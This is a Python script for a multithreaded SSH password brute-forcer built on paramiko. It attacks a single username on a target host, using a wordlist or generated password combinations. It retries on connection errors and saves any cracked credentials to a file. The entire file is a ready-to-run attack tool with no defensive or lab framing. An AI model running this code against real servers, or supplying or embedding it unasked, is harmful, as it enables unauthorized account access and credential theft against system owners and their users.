import argparse
import itertools
import queue
import socket
import threading
import time
from queue import Queue

import paramiko
from colorama import Fore, Style, init
from tqdm import tqdm

init(autoreset=True)

print_lock = threading.Lock()     # to keep log lines tidy
found_event = threading.Event()   # set when we crack the password


def log(color, msg):
    with print_lock:
        print(color + msg + Style.RESET_ALL)


def attempt_login(host, username, password, timeout, banner_timeout, retry_delay, max_retries):
    """
    Try SSH login for a single password.
    Returns:
      True  -> success
      False -> definitively wrong password (AuthenticationException)
    Never returns for transient errors until it gets a definitive result,
    unless max_retries > 0 and is exceeded.
    """
    attempts = 0
    while not found_event.is_set():
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(
                hostname=host,
                port=22,
                username=username,
                password=password,
                timeout=timeout,
                banner_timeout=banner_timeout,
                auth_timeout=timeout,
                look_for_keys=False,
                allow_agent=False,
            )
            try:
                client.close()
            except Exception:
                pass
            return True  # success

        except paramiko.AuthenticationException:
            # Definitive: password is wrong
            return False

        except (paramiko.SSHException, socket.error, OSError) as e:
            # Transient: retry SAME password
            attempts += 1
            if max_retries > 0 and attempts >= max_retries:
                # Even with max retries, we DO NOT skip silently; we will still return None
                # but the caller (worker) will requeue if desired. In this script we simply
                # keep retrying until definitive result (max_retries default=0 => infinite).
                log(Fore.YELLOW, f"[*] Transient error for {username}:{password} -> {e}. Retrying...")
            else:
                log(Fore.CYAN, f"[*] SSH exception for {username}:{password} -> {e}. Retrying...")
            time.sleep(retry_delay)

        finally:
            try:
                client.close()
            except Exception:
                pass


def generate_passwords(chars, min_len, max_len):
    for L in range(min_len, max_len + 1):
        for tup in itertools.product(chars, repeat=L):
            yield ''.join(tup)


def count_passwords(chars, min_len, max_len):
    # compute total count without materializing
    total = 0
    base = len(chars)
    for L in range(min_len, max_len + 1):
        total += base ** L
    return total


def worker(host, user, q: Queue, pbar: tqdm, timeout, banner_timeout, retry_delay, max_retries, savefile):
    while not found_event.is_set():
        try:
            pwd = q.get_nowait()
        except queue.Empty:
            return

        # attempt_login will loop on transient errors until it gets success or auth-fail
        ok = attempt_login(host, user, pwd, timeout, banner_timeout, retry_delay, max_retries)

        # update progress exactly once per unique password
        pbar.update(1)

        if ok:
            with open(savefile, "w", encoding="utf-8") as f:
                f.write(f"{user}:{pwd}\n")
            log(Fore.GREEN, f"\n[+] SUCCESS! {user}:{pwd}")
            log(Fore.GREEN, f"[+] Saved to {savefile}")
            found_event.set()
            # Drain queue quickly so other workers exit fast
            with q.mutex:
                q.queue.clear()
            q.task_done()
            return

        q.task_done()


def main():
    parser = argparse.ArgumentParser(
        description="Multithreaded SSH brute-forcer (single username) with progress bar and no-skips."
    )
    parser.add_argument("host", help="Target host/IP")
    parser.add_argument("-u", "--user", required=True, help="Single username")

    # Either wordlist or generator
    parser.add_argument("-P", "--passlist", help="Password list file")
    parser.add_argument("--generate", action="store_true", help="Generate passwords instead of using a file")
    parser.add_argument("--chars", default="abcdefghijklmnopqrstuvwxyz0123456789",
                        help="Charset for generation (default: letters+digits)")
    parser.add_argument("--min-length", type=int, default=4, help="Minimum generated length")
    parser.add_argument("--max-length", type=int, default=4, help="Maximum generated length")

    # Performance / reliability tuning
    parser.add_argument("--threads", type=int, default=4, help="Number of worker threads")
    parser.add_argument("--timeout", type=float, default=10, help="SSH socket/auth timeout seconds")
    parser.add_argument("--banner-timeout", type=float, default=60, help="SSH banner timeout seconds")
    parser.add_argument("--retry-delay", type=float, default=5, help="Delay between retries for transient errors")
    parser.add_argument("--max-retries", type=int, default=0,
                        help="Max retries per password for transient errors (0 = infinite)")

    parser.add_argument("--out", default="found.txt", help="File to save cracked credentials")

    args = parser.parse_args()

    # Prepare passwords
    if args.passlist:
        with open(args.passlist, "r", encoding="utf-8", errors="ignore") as f:
            pwds = [line.strip() for line in f if line.strip()]
        total = len(pwds)
        log(Fore.CYAN, f"[+] Loaded {total} passwords from {args.passlist}")
    elif args.generate:
        total = count_passwords(args.chars, args.min_length, args.max_length)
        pwds = generate_passwords(args.chars, args.min_length, args.max_length)  # generator
        log(Fore.CYAN, f"[+] Generating passwords on the fly: charset='{args.chars}', "
                       f"length={args.min_length}-{args.max_length}, total={total}")
    else:
        log(Fore.RED, "[-] Provide either --passlist or --generate")
        return

    # Fill a queue (materialize if generator to ensure stable progress total)
    q = Queue()
    if isinstance(pwds, list):
        for p in pwds:
            q.put(p)
    else:
        # pwds is a generator; enqueue all so threads can consume freely
        for p in pwds:
            q.put(p)

    log(Fore.CYAN, f"[+] Host: {args.host}")
    log(Fore.CYAN, f"[+] User: {args.user}")
    log(Fore.CYAN, f"[+] Threads: {args.threads}")

    # Start workers
    with tqdm(total=total, desc="Brute Forcing", unit="pwd") as pbar:
        threads = []
        for _ in range(max(1, args.threads)):
            t = threading.Thread(
                target=worker,
                args=(args.host, args.user, q, pbar, args.timeout, args.banner_timeout,
                      args.retry_delay, args.max_retries, args.out),
                daemon=True
            )
            t.start()
            threads.append(t)

        # Wait for all work to finish or early success
        for t in threads:
            t.join()

    if found_event.is_set():
        log(Fore.GREEN, "[+] Done. Credential found.")
    else:
        log(Fore.RED, "[-] Done. No valid password found.")


if __name__ == "__main__":
    main()
